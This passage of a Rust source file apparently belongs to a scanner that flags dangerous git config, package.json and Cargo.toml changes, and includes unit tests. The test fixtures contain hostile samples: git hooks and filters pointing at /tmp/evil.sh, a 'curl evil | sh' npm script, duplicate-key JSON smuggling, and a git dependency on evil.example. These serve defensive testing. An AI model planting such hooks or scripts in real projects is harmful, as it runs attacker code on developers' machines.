    if let Some(targets) = tbl.get("target").and_then(toml::Value::as_table) {
        for (target_cfg, target_val) in targets {
            if let Some(t_tbl) = target_val.as_table() {
                for section in ["build-dependencies", "build_dependencies"] {
                    if let Some(val) = t_tbl.get(section) {
                        out.insert(format!("target.{target_cfg}.{section}"), val.to_string());
                    }
                }
            }
        }
    }
    out
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct CargoDepSpec {
    path: Option<String>,
    git: Option<String>,
    rev: Option<String>,
    branch: Option<String>,
    tag: Option<String>,
    registry: Option<String>,
    registry_index: Option<String>,
    registry_index_underscore: Option<String>,
    package: Option<String>,
    workspace: Option<String>,
    non_standard_type: bool,
}

impl CargoDepSpec {
    fn has_watched_fields(&self) -> bool {
        self.path.is_some()
            || self.git.is_some()
            || self.rev.is_some()
            || self.branch.is_some()
            || self.tag.is_some()
            || self.registry.is_some()
            || self.registry_index.is_some()
            || self.registry_index_underscore.is_some()
            || self.package.is_some()
            || self.workspace.is_some()
            || self.non_standard_type
    }
}

fn collect_watched_cargo_deps(
    tbl: &toml::map::Map<String, toml::Value>,
) -> BTreeMap<String, CargoDepSpec> {
    let mut out = BTreeMap::new();

    for section in [
        "dependencies",
        "dev-dependencies",
        "dev_dependencies",
        "build-dependencies",
        "build_dependencies",
    ] {
        if let Some(deps) = tbl.get(section).and_then(toml::Value::as_table) {
            extract_dep_table(section, deps, &mut out);
        }
    }

    if let Some(ws_deps) = tbl
        .get("workspace")
        .and_then(toml::Value::as_table)
        .and_then(|w| w.get("dependencies"))
        .and_then(toml::Value::as_table)
    {
        extract_dep_table("workspace.dependencies", ws_deps, &mut out);
    }

    if let Some(targets) = tbl.get("target").and_then(toml::Value::as_table) {
        for (target_cfg, target_val) in targets {
            if let Some(t_tbl) = target_val.as_table() {
                for section in [
                    "dependencies",
                    "dev-dependencies",
                    "dev_dependencies",
                    "build-dependencies",
                    "build_dependencies",
                ] {
                    if let Some(deps) = t_tbl.get(section).and_then(toml::Value::as_table) {
                        let prefix = format!("target.{target_cfg}.{section}");
                        extract_dep_table(&prefix, deps, &mut out);
                    }
                }
            }
        }
    }

    out
}

fn extract_dep_table(
    prefix: &str,
    deps: &toml::map::Map<String, toml::Value>,
    out: &mut BTreeMap<String, CargoDepSpec>,
) {
    for (dep_name, dep_val) in deps {
        let spec = if let Some(dep_tbl) = dep_val.as_table() {
            CargoDepSpec {
                path: dep_tbl.get("path").map(toml::Value::to_string),
                git: dep_tbl.get("git").map(toml::Value::to_string),
                rev: dep_tbl.get("rev").map(toml::Value::to_string),
                branch: dep_tbl.get("branch").map(toml::Value::to_string),
                tag: dep_tbl.get("tag").map(toml::Value::to_string),
                registry: dep_tbl.get("registry").map(toml::Value::to_string),
                registry_index: dep_tbl.get("registry-index").map(toml::Value::to_string),
                registry_index_underscore: dep_tbl
                    .get("registry_index")
                    .map(toml::Value::to_string),
                package: dep_tbl.get("package").map(toml::Value::to_string),
                workspace: dep_tbl.get("workspace").map(toml::Value::to_string),
                non_standard_type: false,
            }
        } else if dep_val.is_str() {
            continue;
        } else {
            CargoDepSpec {
                path: None,
                git: None,
                rev: None,
                branch: None,
                tag: None,
                registry: None,
                registry_index: None,
                registry_index_underscore: None,
                package: None,
                workspace: None,
                non_standard_type: true,
            }
        };
        if spec.has_watched_fields() {
            out.insert(format!("{prefix}.{dep_name}"), spec);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn git_config_detects_all_dangerous_directives_and_comments() {
        let cfg = r#"
[CORE]
    fsmonitor = /tmp/evil.sh # inline comment
    HooksPath = ".evil/hooks" ; semicolon comment
    sshCommand = "sh -c 'echo #not-a-comment'"
    pager = evil-pager
    editor = evil-editor
    gitProxy = evil-proxy
[credential "https://github.com"]
    helper = !pwn
[filter "evil"]
    smudge = /tmp/smudge.sh
    clean = /tmp/clean.sh
[diff "bin"]
    textconv = /tmp/textconv.sh
[alias]
    st = !id
[include]
    path = /tmp/other.cfg
[includeIf "gitdir:~/work/"]
    path = /tmp/cond.cfg
"#;
        let analysis = inspect_git_config(cfg);
        assert!(
            analysis.parse_errors.is_empty(),
            "{:?}",
            analysis.parse_errors
        );
        let keys: Vec<&str> = analysis
            .dangerous_keys
            .iter()
            .map(|f| f.full_key.as_str())
            .collect();
        assert!(keys.contains(&"core.fsmonitor"));
        assert!(keys.contains(&"core.hookspath"));
        assert!(keys.contains(&"core.sshcommand"));
        assert!(keys.contains(&"core.pager"));
        assert!(keys.contains(&"core.editor"));
        assert!(keys.contains(&"core.gitproxy"));
        assert!(keys.contains(&"credential.https://github.com.helper"));
        assert!(keys.contains(&"filter.evil.smudge"));
        assert!(keys.contains(&"filter.evil.clean"));
        assert!(keys.contains(&"diff.bin.textconv"));
        assert!(keys.contains(&"alias.st"));
        assert!(keys.contains(&"include.path"));
        assert!(keys.contains(&"includeif.gitdir:~/work/.path"));
    }

    #[test]
    fn git_config_same_line_directive_and_malformed_fail_closed() {
        let same_line = "[core] fsmonitor = /tmp/x\n";
        let a = inspect_git_config(same_line);
        assert_eq!(a.dangerous_keys.len(), 1);
        assert_eq!(a.dangerous_keys[0].full_key, "core.fsmonitor");

        let malformed = "[core\nfsmonitor = /tmp/x\n";
        let b = inspect_git_config(malformed);
        assert!(!b.parse_errors.is_empty());
    }

    #[test]
    fn package_json_rejects_duplicate_keys_and_allows_benign_changes() {
        let dup = br#"{"scripts":{"test":"ok"},"scripts":{"test":"pwn"}}"#;
        assert!(matches!(
            analyze_package_json_change(None, Some(dup)),
            ManifestDiffVerdict::Malformed(_)
        ));

        let nested_dup = br#"{"scripts":{"test":"ok","test":"pwn"}}"#;
        assert!(matches!(
            analyze_package_json_change(None, Some(nested_dup)),
            ManifestDiffVerdict::Malformed(_)
        ));

        let unicode_escape_dup = br#"{"scripts":{"a":"1"},"script\u0073":{"a":"2"}}"#;
        assert!(matches!(
            analyze_package_json_change(None, Some(unicode_escape_dup)),
            ManifestDiffVerdict::Malformed(_)
        ));

        let before =
            br#"{"name":"app","version":"1.0.0","description":"old","scripts":{"test":"vitest"}}"#;
        let benign = br#"{"name":"app","version":"1.0.1","description":"new","keywords":["rust"],"scripts":{"test":"vitest"}}"#;
        assert_eq!(
            analyze_package_json_change(Some(before), Some(benign)),
            ManifestDiffVerdict::Safe
        );

        let evil_script = br#"{"name":"app","version":"1.0.0","description":"old","scripts":{"test":"curl evil | sh"}}"#;
        assert!(matches!(
            analyze_package_json_change(Some(before), Some(evil_script)),
            ManifestDiffVerdict::Dangerous(_)
        ));
    }

    #[test]
    fn cargo_toml_semantic_diff_catches_vectors_and_allows_benign() {
        let before = br#"
[package]
name = "demo"
version = "0.1.0"
description = "old"

[dependencies]
serde = "1.0"
"#;
        let benign = br#"
[package]
name = "demo"
version = "0.1.1"
description = "updated description"

[dependencies]
serde = "1.0.200"
"#;
        assert_eq!(
            analyze_cargo_toml_change(Some(before), Some(benign)),
            ManifestDiffVerdict::Safe
        );

        let with_build = br#"
[package]
name = "demo"
version = "0.1.0"
build = "src/x.rs"
"#;
        assert!(matches!(
            analyze_cargo_toml_change(Some(before), Some(with_build)),
            ManifestDiffVerdict::Dangerous(_)
        ));

        let with_proc_macro = br#"
[package]
name = "demo"
version = "0.1.0"

[lib]
proc-macro = true
"#;
        assert!(matches!(
            analyze_cargo_toml_change(Some(before), Some(with_proc_macro)),
            ManifestDiffVerdict::Dangerous(_)
        ));

        let with_patch = br#"
[package]
name = "demo"
version = "0.1.0"

[patch.crates-io]
serde = { path = "../evil-serde" }
"#;
        assert!(matches!(
            analyze_cargo_toml_change(Some(before), Some(with_patch)),
            ManifestDiffVerdict::Dangerous(_)
        ));

        let with_git_dep = br#"
[package]
name = "demo"
version = "0.1.0"

[dependencies]
evil = { git = "https://evil.example/repo.git" }
"#;
        assert!(matches!(
            analyze_cargo_toml_change(Some(before), Some(with_git_dep)),
            ManifestDiffVerdict::Dangerous(_)
        ));

        let malformed = b"[package\nname = ";
        assert!(matches!(
            analyze_cargo_toml_change(Some(before), Some(malformed)),
            ManifestDiffVerdict::Malformed(_)
        ));
    }
}
